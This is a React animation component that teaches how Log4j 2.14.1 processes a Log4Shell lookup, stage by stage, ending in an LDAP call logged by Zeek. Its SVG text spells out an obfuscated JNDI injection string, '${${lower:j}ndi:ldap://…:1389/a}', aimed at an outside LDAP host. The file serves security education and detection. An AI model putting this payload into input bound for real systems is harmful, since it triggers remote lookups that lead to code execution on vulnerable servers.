'use client';

import { useCallback } from 'react';
import gsap from 'gsap';
import { AnimeClipStage, type ClipTimelineApi } from '../../AnimeClipStage';
import { FilmBackdrop } from '../../FilmBackdrop';
import { clipPace } from '../../clipPace';
import { INK, T } from './parts';

/** A line of text goes down four stairs of code and leaves the last one as a network connection. */

const BEATS = [
  {
    id: 0,
    tag: '01',
    title: 'The message is searched for an expression',
    story: 'The text should only be written down. The writer reads it first and finds a special sign.',
    technical: 'MessagePatternConverter.format() finds "${" in the message and passes the text on.',
  },
  {
    id: 1,
    tag: '02',
    title: 'The inner expression is worked out first',
    story: 'The roundabout part becomes one plain letter, and the disguise is gone.',
    technical: 'StrSubstitutor.replace() turns ${lower:j} into j.',
  },
  {
    id: 2,
    tag: '03',
    title: 'The word before the colon selects a helper',
    story: 'A list says which helper is responsible for this word. The list has an entry for it.',
    technical: 'Interpolator looks up the key jndi in strLookupMap and gets the object JndiLookup.',
  },
  {
    id: 3,
    tag: '04',
    title: 'The helper opens a connection before the line is written',
    story: 'The helper calls the address in the text. The line in the log is still not written.',
    technical: 'JndiLookup.lookup() → JndiManager.lookup() → LDAP to 198.51.100.42, port 1389. Zeek writes the search to ldap_search.log.',
  },
];

const CAMERAS = [
  { id: 'ALL STAIRS', transform: 'scale(1)' },
  { id: 'EXPRESSION', transform: 'scale(1.45) translate(15%, 14%)' },
  { id: 'TABLE', transform: 'scale(1.45) translate(-4%, -4%)' },
  { id: 'NETWORK', transform: 'scale(1.45) translate(-15%, -12%)' },
];

const STAIRS = [
  { x: 40, y: 140, name: 'MessagePatternConverter', job: 'finds the sign ${' },
  { x: 280, y: 236, name: 'StrSubstitutor', job: 'solves inner parts' },
  { x: 520, y: 332, name: 'Interpolator', job: 'selects a helper' },
  { x: 760, y: 428, name: 'JndiLookup', job: 'asks a directory' },
] as const;

const KEYS = ['date', 'env', 'lower', 'jndi'] as const;

export function Log4jStep2LookupClip() {
  const build = useCallback(({ q, setBeat }: ClipTimelineApi) => {
    const tl = gsap.timeline({ defaults: { ease: 'power2.inOut' } });
    const step = (i: number) => q(`.stair-${i} .edge`);

    gsap.set(q('.raw'), { x: 40, y: 0, autoAlpha: 1 });
    gsap.set(q('.solved, .prefix, .address, .zeek, .wire, .server-lit, .mark, .scan'), { autoAlpha: 0 });
    gsap.set(q('.solved'), { x: 280, y: 0 });
    gsap.set(q('.prefix'), { x: 520, y: 0 });
    gsap.set(q('.address'), { x: 590, y: 0 });
    gsap.set(q('.edge'), { attr: { stroke: INK.line } });
    gsap.set(q('.wire'), { attr: { x2: 992 } });
    gsap.set(q('.key-jndi'), { attr: { fill: INK.text } });

    tl.addLabel('beat0', 0).call(() => setBeat(0), [], 'beat0');
    tl.to(step(0), { attr: { stroke: INK.amber }, duration: 0.5 }, 'beat0+=0.4');
    tl.to(q('.mark'), { autoAlpha: 1, duration: clipPace.teach }, 'beat0+=0.9');
    tl.to({}, { duration: clipPace.hold });

    tl.addLabel('beat1').call(() => setBeat(1), [], 'beat1');
    tl.set(q('.mark'), { autoAlpha: 0 }, 'beat1');
    tl.to(q('.raw'), { x: 280, y: 96, duration: clipPace.travel }, 'beat1');
    tl.to(step(1), { attr: { stroke: INK.amber }, duration: 0.4 }, 'beat1+=0.9');
    tl.to(q('.raw .inner'), { attr: { fill: INK.amber }, duration: 0.4 }, 'beat1+=1.3');
    tl.to(q('.raw'), { autoAlpha: 0, duration: 0.5 }, 'beat1+=2.4');
    tl.to(q('.solved'), { autoAlpha: 1, duration: 0.5 }, 'beat1+=2.9');
    tl.to({}, { duration: clipPace.hold + 0.4 });

    tl.addLabel('beat2').call(() => setBeat(2), [], 'beat2');
    tl.to(q('.solved'), { x: 520, y: 96, duration: clipPace.travel }, 'beat2');
    tl.to(step(2), { attr: { stroke: INK.amber }, duration: 0.4 }, 'beat2+=0.9');
    tl.set(q('.solved'), { autoAlpha: 0 }, 'beat2+=1.4');
    tl.set(q('.prefix, .address'), { autoAlpha: 1 }, 'beat2+=1.4');
    tl.set(q('.scan'), { autoAlpha: 1, y: 0 }, 'beat2+=1.6');
    KEYS.slice(1).forEach((_, i) => tl.to(q('.scan'), { y: (i + 1) * 26, duration: 0.55 }, `beat2+=${1.9 + i * 0.75}`));
    tl.to(q('.key-jndi'), { attr: { fill: INK.red }, duration: 0.3 }, 'beat2+=4');
    tl.to({}, { duration: clipPace.hold });

    tl.addLabel('beat3').call(() => setBeat(3), [], 'beat3');
    tl.set(q('.prefix'), { autoAlpha: 0.35 }, 'beat3');
    tl.to(q('.address'), { x: 760, y: 96, duration: clipPace.travel }, 'beat3');
    tl.to(step(3), { attr: { stroke: INK.red }, duration: 0.4 }, 'beat3+=1');
    tl.set(q('.wire'), { autoAlpha: 1 }, 'beat3+=1.4');
    tl.to(q('.wire'), { attr: { x2: 1034 }, duration: clipPace.teach, ease: 'none' }, 'beat3+=1.4');
    tl.to(q('.server-lit'), { autoAlpha: 1, duration: 0.4 }, 'beat3+=3');
    tl.to(q('.zeek'), { autoAlpha: 1, duration: 0.5 }, 'beat3+=3.4');
    tl.to({}, { duration: clipPace.end });
    return tl;
  }, []);

  return (
    <AnimeClipStage testId="technical-clip-log4j-step2" stageLabel="STEP #2" mitreId="T1190" beats={BEATS} cameras={CAMERAS} build={build}>
      <svg viewBox="0 0 1200 640" className="block h-full w-full" role="img" aria-label="The logged text passes four code stages of Log4j 2.14.1 and becomes an LDAP connection">
        <FilmBackdrop prefix="l4s2" />
        <T x={1160} y={40} textAnchor="end" fill={INK.sky} fontWeight={700}>java PID 4418</T>
        <T x={1160} y={64} textAnchor="end" fill={INK.dim}>log4j-core 2.14.1</T>
        <T x={40} y={56} fill={INK.dim}>message to be logged</T>

        {STAIRS.map((s, i) => (
          <g key={s.name} className={`stair-${i}`}>
            <rect className="edge" x={s.x} y={s.y} width={226} height={i === 2 ? 212 : 76} rx={10} fill={INK.panel} stroke={INK.line} strokeWidth={2.6} />
            <T x={s.x + 12} y={s.y + 30} size={s.name.length > 20 ? 14.6 : 15.5} fontWeight={700}>{s.name}</T>
            <T x={s.x + 12} y={s.y + 56} size={15.5} fill={INK.dim}>{s.job}</T>
          </g>
        ))}

        <g className="scan"><rect x={526} y={404} width={214} height={26} rx={5} fill="#78350f" fillOpacity={0.75} stroke={INK.amber} strokeWidth={1.6} /></g>
        {KEYS.map((k, i) => (
          <T key={k} x={536} y={423 + i * 26} size={15.5} className={`key-${k}`}>{`${k.padEnd(6)}${{ date: 'DateLookup', env: 'Environment…', lower: 'LowerLookup', jndi: 'JndiLookup' }[k]}`}</T>
        ))}
        <T x={536} y={531} size={15.5} fill={INK.dim}>strLookupMap</T>

        <g className="raw">
          <T x={0} y={122}>{'${'}<tspan className="inner">{'${lower:j}'}</tspan>{'ndi:ldap://198.51.100.42:1389/a}'}</T>
        </g>
        <rect className="mark" x={38} y={103} width={23} height={27} rx={4} fill="none" stroke={INK.amber} strokeWidth={2.4} />
        <g className="solved">
          <T x={0} y={218}>{'${'}<tspan fill={INK.red} fontWeight={700}>jndi</tspan>{':ldap://198.51.100.42:1389/a}'}</T>
        </g>
        <g className="prefix"><T x={0} y={314} fill={INK.red} fontWeight={700}>jndi :</T></g>
        <g className="address"><T x={0} y={314}>ldap://198.51.100.42:1389/a</T></g>

        <line x1={1016} y1={436} x2={1016} y2={600} stroke={INK.dim} strokeWidth={2} strokeDasharray="6 7" />
        <T x={1006} y={600} textAnchor="end" size={15.5} fill={INK.dim}>company</T>
        <T x={1026} y={600} size={15.5} fill={INK.dim}>internet</T>
        <line className="wire" x1={990} y1={466} x2={1034} y2={466} stroke={INK.red} strokeWidth={4} markerEnd="url(#l4s2-arrow-rose)" />
        <rect x={1040} y={428} width={150} height={76} rx={10} fill="#2b0d16" stroke={INK.line} strokeWidth={2} />
        <rect className="server-lit" x={1040} y={428} width={150} height={76} rx={10} fill="none" stroke={INK.red} strokeWidth={3} />
        <T x={1115} y={458} textAnchor="middle" size={15.5} fontWeight={700}>198.51.100.42</T>
        <T x={1115} y={484} textAnchor="middle" size={15.5} fill={INK.dim}>LDAP 1389</T>

        <rect x={40} y={436} width={440} height={76} rx={10} fill={INK.panel} stroke={INK.line} strokeWidth={2} />
        <T x={56} y={466} size={15.5} fill={INK.dim}>application log on disk</T>
        <T x={56} y={494} size={15.5}>no line of this request yet ▮</T>
        <g className="zeek">
          <rect x={40} y={556} width={680} height={64} rx={10} fill="#07231a" stroke={INK.green} strokeWidth={2} />
          <T x={56} y={582} size={15.5} fill={INK.green} fontWeight={700}>Zeek ldap_search.log</T>
          <T x={56} y={606} size={15.5}>10.20.40.22 → 198.51.100.42:1389 base_object=a</T>
        </g>
      </svg>
    </AnimeClipStage>
  );
}
